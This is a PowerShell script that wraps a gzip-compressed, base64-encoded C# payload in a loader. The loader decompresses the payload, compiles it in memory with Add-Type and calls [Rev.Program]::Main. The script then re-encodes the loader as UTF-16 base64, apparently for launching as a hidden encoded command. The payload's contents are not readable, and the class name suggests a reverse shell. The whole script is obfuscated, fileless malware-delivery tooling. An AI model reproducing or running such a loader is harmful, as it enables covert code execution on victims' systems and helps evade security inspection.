$originalText = @'
$compressed = "H4sIAAAAAAAEALVWy27bOhDdB8g/EFrJuAZv0zcatICbOhcGmgdit130dkFTY5kIRQrkKLYb5N87FBVbcWo76WM2jIbDM2eeTuWVydlw4RGKw/29qvXJTwH50MpLQL9+NYI5rusGZ+uaD0rkxnpU8h7ARWVQFcAHBsHZcgjuSknwh2x/b3/PiAJ8KSSwC7hi16RjJGU11koyqYX37NzZ3IlieRlk9dfXD1oPitI6TJNLcAb0s6c80zrpfFsZNXgeBRFkFBAZMuJzjo59Vg4roXtaW5k2Ol32ssyB911WKYMsmw3Vd2g+JtGWoKwZLcqVmogiSOwc/hWeRw4EwmhKR7biGb97iE6NK4QWYRTyMrJeGpPO4TKypfpcUHqBfC0f174ovGMt8rZl9DbIQoh/IrSxtfq2AE32HliCU5g1D7rMVhjVupzoM5216rDJ/5VVGTsRyqSeMmfyr9+YcLnvsOvViyDoFuuqILG/05Esj7QC8izj8ZYZmLGlOk1eP+UHBy/4K37w/HnSZS9JOvecrKEOkZJcENP6eNtg8/8A4026GSFINLqgOoFjLh6RV/smjfDtXv050BenqFRsFo82ULy5BaLx7FVoj3Xlp2SGrgJ2swV9NlUa0mC2NZratHbEa39p8o4l21gHiTVlssiISUwBD2F/VAbSXY/VhDVNwQf+tNL6zPWLEhcpwVHmx4R3eQdiO9yGDloX6lnaiZ6VTYqb751sg5S8HuyBmVh+TFk9pWkmmIQIc5hD8kiInsurgjrOB4x/JUvYPyGVj0T55GE4Ba37c5C0mAhrIrSHR6JcQKYczTJpTCZcdlZhWWHTX7+J1XfOukdDpXfXyiZpZvkECusWzUQXviluW7tjmu8xaKWBvxeU5BqFH9lyMbJp4R/SMHfB6jz8JtYXofDYuv5c4YNaNsh4gUB7d1xNJvVmKTwf2Z5zYvFgiLh7ms0QgbrsSbfB5B/B5Dj9JbC+kTYLO6A3PBoMwvJ9T3R9mvxvkk7t46BzuGP0g9xsN7lh9H+EnLK0P5dQhp9ctnsfBmnvxHqtJXUZ39TTCvyEdofIYVfoW9htuPqJek11G9J1++KmSVU4Sf0DN+gGfYsKAAA="

$data = [Convert]::FromBase64String($compressed)
$ms = New-Object System.IO.MemoryStream($data, $false)
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Decompress)
$sr = New-Object System.IO.StreamReader($cs)
$code = $sr.ReadToEnd()

Add-Type -TypeDefinition $code -Language CSharp

[Rev.Program]::Main($null)

'@


$bytes = [System.Text.Encoding]::Unicode.GetBytes($originalText)


$base64String = [System.Convert]::ToBase64String($bytes)


Write-Host "--- Base64 str ---" -ForegroundColor Cyan
$base64String
